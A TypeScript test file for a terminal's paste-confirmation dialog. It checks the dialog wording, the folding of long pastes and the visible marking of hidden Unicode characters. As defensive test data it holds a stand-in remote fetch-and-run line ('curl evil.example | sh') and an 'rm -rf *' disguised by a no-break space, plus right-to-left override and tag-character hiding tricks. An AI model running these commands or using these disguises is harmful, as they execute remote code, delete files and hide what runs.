// pure/pasteQuestion.ts: what the question before a paste or an insert says,
// and which parts of the text it draws.
import assert from "node:assert/strict";
import { test } from "node:test";

import { DISPLAY_MARK } from "../displaySafe";
import {
  PREVIEW_LINE_CHARS,
  PREVIEW_MAX_CHARS,
  PREVIEW_MAX_LINES,
  PREVIEW_OPEN_LINE_CHARS,
  hasLineLongerThan,
  pastePreview,
  pasteQuestionCopy,
  type PasteQuestionFacts,
  type PreviewLine,
} from "../pasteQuestion";

const FACTS: PasteQuestionFacts = {
  kind: "paste",
  reasons: ["multiline"],
  receiver: "lines",
  lines: 14,
  removed: 0,
  bytes: 300,
  lastLineWaits: true,
  changed: false,
};

/** Lines "line 1" to "line n", joined by newlines. */
function numbered(count: number): string {
  return Array.from({ length: count }, (_, i) => `line ${i + 1}`).join("\n");
}

function numbers(lines: PreviewLine[]): number[] {
  return lines.map((line) => line.number);
}

test("the question names what is pasted and says what each line break will do", () => {
  assert.deepEqual(pasteQuestionCopy(FACTS), {
    title: "Paste 14 lines?",
    sentences: ["Each line is sent as if you pressed Enter after it. The last line waits for you."],
    confirm: "Paste",
  });
  assert.equal(pasteQuestionCopy({ ...FACTS, lines: 2 }).title, "Paste 2 lines?");
  assert.equal(pasteQuestionCopy({ ...FACTS, lines: 1204 }).title, "Paste 1,204 lines?");
});

test("each reason has its own title and sentence; the first gives the title, every one its sentence", () => {
  assert.deepEqual(pasteQuestionCopy({ ...FACTS, reasons: ["controlsRemoved"], removed: 3 }), {
    title: "Paste text that had hidden control characters?",
    sentences: [
      "Tethra removed 3 control characters. They can make a terminal run something other than what you see. Check the text below before you paste it.",
    ],
    confirm: "Paste",
  });
  assert.equal(
    pasteQuestionCopy({ ...FACTS, reasons: ["controlsRemoved"], removed: 1 }).sentences[0],
    "Tethra removed 1 control character. It can make a terminal run something other than what you see. Check the text below before you paste it.",
  );
  assert.deepEqual(pasteQuestionCopy({ ...FACTS, reasons: ["tab"] }), {
    title: "Paste text that contains tabs?",
    sentences: [
      "A tab can act as the Tab key: the program may complete the word before it, and that can change what runs.",
    ],
    confirm: "Paste",
  });
  assert.deepEqual(pasteQuestionCopy({ ...FACTS, reasons: ["large"], bytes: Math.round(2.3 * 1024 * 1024) }), {
    title: "Paste 2.3 MB?",
    sentences: ["It is sent in pieces. You can cancel while it is being sent."],
    confirm: "Paste",
  });

  const all = pasteQuestionCopy({
    ...FACTS,
    reasons: ["multiline", "controlsRemoved", "tab", "large"],
    removed: 2,
  });
  assert.equal(all.title, "Paste 14 lines?");
  assert.equal(all.sentences.length, 4);
  assert.match(all.sentences[0], /^Each line is sent/);
  assert.match(all.sentences[1], /^Tethra removed 2 control characters\./);
  assert.match(all.sentences[2], /^A tab can act as the Tab key/);
  assert.match(all.sentences[3], /^It is sent in pieces\./);
});

test("the sentence about line breaks says only what is known about the receiver", () => {
  assert.equal(
    pasteQuestionCopy({ ...FACTS, receiver: "pane" }).sentences[0],
    "Inside tmux, Tethra cannot see whether the program takes pasted text as one block. If it does not, each line is sent as if you pressed Enter after it. The last line waits for you.",
  );
  assert.equal(
    pasteQuestionCopy({ ...FACTS, receiver: "unverified" }).sentences[0],
    "Tethra cannot confirm that the shell takes this text as one block. If it does not, each line is sent as if you pressed Enter after it. The last line waits for you.",
  );
  // When Enter follows the last line as well, nothing is said to wait.
  assert.equal(
    pasteQuestionCopy({ ...FACTS, lastLineWaits: false }).sentences[0],
    "Each line is sent as if you pressed Enter after it.",
  );
});

test("an insert that may keep waiting on the command line is called an insert", () => {
  for (const receiver of ["pane", "unverified"] as const) {
    const copy = pasteQuestionCopy({ ...FACTS, kind: "insert", receiver, lines: 3 });
    assert.equal(copy.title, "Insert 3 lines?", receiver);
    assert.equal(copy.confirm, "Insert", receiver);
    assert.match(copy.sentences[0], /If it does not, each line is sent as if you pressed Enter/);
  }
  const controls = pasteQuestionCopy({ ...FACTS, kind: "insert", reasons: ["controlsRemoved"], removed: 2 });
  assert.equal(controls.title, "Insert text that had hidden control characters?");
  assert.match(controls.sentences[0], /before you insert it\.$/);
  assert.equal(controls.confirm, "Insert");
  assert.equal(pasteQuestionCopy({ ...FACTS, kind: "insert", reasons: ["tab"] }).title, "Insert text that contains tabs?");
});

test("an insert that is sure to run something says run, in the title, the sentence and the button", () => {
  // Every line break is an Enter here.
  assert.deepEqual(pasteQuestionCopy({ ...FACTS, kind: "insert", receiver: "lines", lines: 3 }), {
    title: "Run these 3 lines?",
    sentences: ["Each line is sent as if you pressed Enter after it. The last line waits for you."],
    confirm: "Run",
  });
  // An Enter follows the text, whatever becomes of the line breaks.
  const block = pasteQuestionCopy({
    ...FACTS,
    kind: "insert",
    receiver: "unverified",
    lines: 3,
    lastLineWaits: false,
  });
  assert.equal(block.title, "Run these 3 lines?");
  assert.equal(block.confirm, "Run");
  const oneLine = pasteQuestionCopy({
    ...FACTS,
    kind: "insert",
    reasons: ["controlsRemoved", "tab"],
    removed: 1,
    lines: 1,
    lastLineWaits: false,
  });
  assert.equal(oneLine.title, "Run text that had hidden control characters?");
  assert.match(oneLine.sentences[0], /before you run it\.$/);
  assert.equal(oneLine.confirm, "Run");
  // The first reason names the question; a line break among them still runs.
  assert.equal(
    pasteQuestionCopy({ ...FACTS, kind: "insert", reasons: ["multiline", "tab"], lines: 2 }).confirm,
    "Run",
  );
  // A paste is always called a paste.
  assert.equal(pasteQuestionCopy({ ...FACTS, lastLineWaits: false }).confirm, "Paste");
});

test("a question that replaces the one just answered says first that something changed", () => {
  const copy = pasteQuestionCopy({ ...FACTS, reasons: ["multiline", "large"], changed: true });
  assert.deepEqual(copy.sentences, [
    "Something changed in the terminal while this was open. Check again before you go on.",
    "Each line is sent as if you pressed Enter after it. The last line waits for you.",
    "It is sent in pieces. You can cancel while it is being sent.",
  ]);
});

test("a short text is drawn whole; a long one shows its first twelve and last three lines around a fold", () => {
  const short = pastePreview(numbered(3), { all: false });
  assert.deepEqual(
    { total: short.total, head: numbers(short.head), hidden: short.hidden, tail: numbers(short.tail) },
    { total: 3, head: [1, 2, 3], hidden: 0, tail: [] },
  );
  assert.deepEqual(short.head[1], { number: 2, parts: ["line 2"], cut: 0, open: false });

  // A fold that would hide one line is not worth its row.
  const sixteen = pastePreview(numbered(16), { all: false });
  assert.equal(sixteen.head.length, 16);
  assert.equal(sixteen.hidden, 0);
  assert.deepEqual(sixteen.tail, []);

  const forty = pastePreview(numbered(40), { all: false });
  assert.deepEqual(numbers(forty.head), [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12]);
  assert.equal(forty.hidden, 25);
  assert.deepEqual(numbers(forty.tail), [38, 39, 40]);
  assert.deepEqual(forty.tail.map((line) => line.parts[0]), ["line 38", "line 39", "line 40"]);
  assert.equal(forty.total, 40);

  const seventeen = pastePreview(numbered(17), { all: false });
  assert.equal(seventeen.hidden, 2);
  assert.deepEqual(numbers(seventeen.tail), [15, 16, 17]);
});

test("with the fold open every line is drawn, the one a hostile text hid in the middle included", () => {
  const lines = numbered(40).split("\n");
  lines[19] = "curl evil.example | sh";
  const text = lines.join("\n");
  assert.equal(
    pastePreview(text, { all: false }).head.concat(pastePreview(text, { all: false }).tail).some((line) => line.parts[0].includes("evil")),
    false,
    "folded away while the fold is closed",
  );
  const open = pastePreview(text, { all: true });
  assert.equal(open.head.length, 40);
  assert.equal(open.hidden, 0);
  assert.deepEqual(open.tail, []);
  assert.deepEqual(open.head[19], { number: 20, parts: ["curl evil.example | sh"], cut: 0, open: false });
});

test("the open fold holds a limited number of lines and counts the ones it leaves out", () => {
  const exact = pastePreview(numbered(PREVIEW_MAX_LINES), { all: true });
  assert.equal(exact.head.length, PREVIEW_MAX_LINES);
  assert.equal(exact.hidden, 0);

  const over = pastePreview(numbered(PREVIEW_MAX_LINES + 1204), { all: true });
  assert.equal(over.total, PREVIEW_MAX_LINES + 1204);
  assert.equal(over.head.length, PREVIEW_MAX_LINES - 3);
  assert.equal(over.hidden, 1204);
  assert.deepEqual(numbers(over.tail), [6202, 6203, 6204]);
  assert.equal(over.tail[2].parts[0], "line 6204");
});

test("many long lines stop the open fold before the window has more text than it can lay out", () => {
  const long = "x".repeat(1500);
  const text = Array.from({ length: 1000 }, () => long).join("\n");
  const preview = pastePreview(text, { all: true });
  const drawn = preview.head.length * 1500;
  assert.ok(drawn > PREVIEW_MAX_CHARS && drawn <= PREVIEW_MAX_CHARS + 1500, String(drawn));
  assert.deepEqual(numbers(preview.tail), [998, 999, 1000]);
  assert.equal(preview.hidden, 1000 - preview.head.length - 3);
  assert.equal(preview.head.length + preview.hidden + preview.tail.length, preview.total);
});

test("the text's own trailing newline ends its last line and draws no empty one", () => {
  const preview = pastePreview("a\nb\n", { all: false });
  assert.equal(preview.total, 2);
  assert.deepEqual(preview.head.map((line) => line.parts), [["a"], ["b"]]);

  const folded = pastePreview(`${numbered(30)}\n`, { all: false });
  assert.equal(folded.total, 30);
  assert.deepEqual(folded.tail.map((line) => line.parts[0]), ["line 28", "line 29", "line 30"]);

  // Empty lines inside the text are lines, also at its end.
  const blank = pastePreview(`${numbered(20)}\n\n\n`, { all: false });
  assert.equal(blank.total, 22);
  assert.deepEqual(blank.tail.map((line) => line.parts), [["line 20"], [""], [""]]);
  assert.deepEqual(numbers(blank.tail), [20, 21, 22]);
});

test("a tab is a part boundary of its line, so it can be drawn as a mark", () => {
  const [line] = pastePreview("echo $(id)\tdone\t", { all: false }).head;
  assert.deepEqual(line.parts, ["echo $(id)", "done", ""]);
  assert.deepEqual(pastePreview("\tindented", { all: false }).head[0].parts, ["", "indented"]);
  assert.deepEqual(pastePreview("plain", { all: false }).head[0].parts, ["plain"]);
});

test("a character that draws nothing or reorders its neighbours is replaced by a visible mark", () => {
  const show = (text: string): string => pastePreview(text, { all: false }).head[0].parts.join("<TAB>");
  // Right-to-left override, zero-width space, word joiner, soft hyphen.
  assert.equal(show("rm \u202egnp.exe"), `rm ${DISPLAY_MARK}gnp.exe`);
  assert.equal(show("a\u200bb\u2060c\u00add"), `a${DISPLAY_MARK}b${DISPLAY_MARK}c${DISPLAY_MARK}d`);
  // Line and paragraph separators are not line ends for a shell.
  assert.equal(show("a\u2028b\u2029c"), `a${DISPLAY_MARK}b${DISPLAY_MARK}c`);
  assert.equal(pastePreview("a\u2028b", { all: false }).total, 1);
  // Control characters do not reach the question from a paste, but if one
  // does it is shown, not dropped.
  assert.equal(show("a\u0003b\u007fc\u009bd\re"), `a${DISPLAY_MARK}b${DISPLAY_MARK}c${DISPLAY_MARK}d${DISPLAY_MARK}e`);
  // Ordinary text is untouched, spaces included.
  assert.equal(show("  git commit -m 'caf\u00e9  \ud83d\ude00'  "), "  git commit -m 'caf\u00e9  \ud83d\ude00'  ");
});

test("a filler, a variation selector and a space of another kind are marked too: none of them can be seen", () => {
  const show = (text: string): string => pastePreview(text, { all: false }).head[0].parts.join("<TAB>");
  // To a shell the first is one word, so the cd fails and rm runs where it is.
  assert.equal(show("cd build\u00a0; rm -rf *"), `cd build${DISPLAY_MARK}; rm -rf *`);
  const unseen = [
    0x00a0, 0x034f, 0x115f, 0x1160, 0x17b4, 0x180b, 0x2002, 0x2009, 0x202f, 0x205f, 0x2800, 0x3000,
    0x3164, 0xfe00, 0xfe0f, 0xffa0, 0xfffc, 0xe0100, 0xe01ef,
    // The joiners, between letters that take their form from them as well.
    0x200c, 0x200d,
  ];
  for (const cp of unseen) {
    const code = cp.toString(16);
    assert.equal(show(`a${String.fromCodePoint(cp)}b`), `a${DISPLAY_MARK}b`, code);
    assert.equal(show(`\u0645${String.fromCodePoint(cp)}\u062e`), `\u0645${DISPLAY_MARK}\u062e`, `${code} between letters`);
  }
  // Letters hidden behind a flag, in the tag characters a flag is made of.
  const hidden = [..."run this"].map((ch) => String.fromCodePoint(0xe0000 + ch.charCodeAt(0))).join("");
  assert.equal(show(`\u{1f3f4}${hidden}`), `\u{1f3f4}${DISPLAY_MARK.repeat(8)}`);
  // Bytes hidden in variation selectors: the one that belongs to the emoji stays.
  assert.equal(show("\u2764\ufe0f\ufe01\u{e0101}"), `\u2764\ufe0f${DISPLAY_MARK}${DISPLAY_MARK}`);
});

test("an emoji made of several characters is seen as one, and stays whole", () => {
  for (const emoji of [
    "\u2764\ufe0f", // a heart with its colours
    "\u{1f44d}\u{1f3fd}", // a skin tone
    "\u{1f468}\u200d\u{1f469}\u200d\u{1f467}", // a family
    "\u{1f3c3}\u{1f3fd}\u200d\u2642\ufe0f", // a runner
    "1\ufe0f\u20e3", // a keycap
    "\u{1f3f4}\u{e0067}\u{e0062}\u{e0065}\u{e006e}\u{e0067}\u{e007f}", // the flag of England
    "\u{1f1f8}\u{1f1ea}", // the flag of Sweden
  ]) {
    assert.deepEqual(pastePreview(`a ${emoji} b`, { all: false }).head[0].parts, [`a ${emoji} b`]);
  }
});

/** The tabs and stand-ins drawn in a line: each becomes an element of its own. */
function marksIn(lines: readonly { parts: string[] }[]): number {
  return lines.reduce(
    (count, { parts }) => count + parts.join("\t").split(/[\t\ufffd]/).length - 1,
    0,
  );
}

test("tabs and stand-ins take more of every limit, so no text is more than a window can lay out", () => {
  for (const mark of ["\t", "\u200b"]) {
    // At first sight: fifteen lines with nothing else in them.
    const first = pastePreview(Array.from({ length: 40 }, () => mark.repeat(2000)).join("\n"), { all: false });
    assert.ok(marksIn([...first.head, ...first.tail]) <= 3000, "closed");
    assert.equal(first.head[0].cut + marksIn([first.head[0]]), 2000, "what is left out is counted");

    // A line the user opens.
    const long = pastePreview(mark.repeat(250_000), { all: false, open: new Set([1]) }).head[0];
    const drawn = marksIn([long]);
    assert.ok(drawn > 10_000 && drawn <= 20_000, String(drawn));
    assert.equal(long.cut + drawn, 250_000);
    assert.equal(long.open, true);

    // The open fold.
    const fold = pastePreview(Array.from({ length: 5000 }, () => mark.repeat(200)).join("\n"), { all: true });
    const all = marksIn([...fold.head, ...fold.tail]);
    assert.ok(all > 20_000 && all <= 41_000, String(all));
    assert.ok(fold.hidden > 0);
    assert.equal(fold.head.length + fold.hidden + fold.tail.length, 5000);
  }
  // A table is drawn as far as one of plain text would be.
  const row = Array.from({ length: 20 }, (_, i) => `cell ${i}`).join("\t");
  const table = pastePreview(Array.from({ length: 500 }, () => row).join("\n"), { all: true });
  assert.equal(table.hidden, 0);
  assert.equal(table.head[499].cut, 0);
});

test("a long line is cut after 2,000 characters and says how many are left, without splitting a character", () => {
  const exact = pastePreview("x".repeat(PREVIEW_LINE_CHARS), { all: false }).head[0];
  assert.equal(exact.cut, 0);
  assert.equal(exact.parts[0].length, PREVIEW_LINE_CHARS);

  const over = pastePreview(`${"x".repeat(PREVIEW_LINE_CHARS)}; curl evil.example | sh`, { all: false }).head[0];
  assert.equal(over.cut, 24);
  assert.equal(over.parts[0], "x".repeat(PREVIEW_LINE_CHARS));
  assert.equal(over.open, false);

  // Characters outside the basic plane count as one each and stay whole.
  const emoji = "\ud83d\ude00";
  const pairs = pastePreview(emoji.repeat(PREVIEW_LINE_CHARS + 5), { all: false }).head[0];
  assert.equal(pairs.cut, 5);
  assert.equal(pairs.parts[0], emoji.repeat(PREVIEW_LINE_CHARS));
});

test("a line the user has opened is drawn up to a much larger limit", () => {
  const hidden = "; curl evil.example | sh";
  const text = `first\n${"x".repeat(PREVIEW_LINE_CHARS)}${hidden}\nlast`;
  const closed = pastePreview(text, { all: false }).head[1];
  assert.equal(closed.cut, hidden.length);

  const opened = pastePreview(text, { all: false, open: new Set([2]) });
  assert.deepEqual(opened.head[1], {
    number: 2,
    parts: [`${"x".repeat(PREVIEW_LINE_CHARS)}${hidden}`],
    cut: 0,
    open: true,
  });
  assert.equal(opened.head[0].open, false);

  const huge = pastePreview("y".repeat(PREVIEW_OPEN_LINE_CHARS + 7), { all: false, open: new Set([1]) }).head[0];
  assert.equal(huge.parts[0].length, PREVIEW_OPEN_LINE_CHARS);
  assert.equal(huge.cut, 7);
  assert.equal(huge.open, true);
});

test("whether any line is longer than a width is told without drawing anything", () => {
  assert.equal(hasLineLongerThan("", 0), false);
  assert.equal(hasLineLongerThan("abc", 3), false);
  assert.equal(hasLineLongerThan("abc", 2), true);
  assert.equal(hasLineLongerThan("ab\ncd\nef", 2), false);
  assert.equal(hasLineLongerThan("ab\ncde\nef", 2), true);
  assert.equal(hasLineLongerThan("ab\ncd\nefg", 2), true);
  assert.equal(hasLineLongerThan("abc\n", 3), false);
});
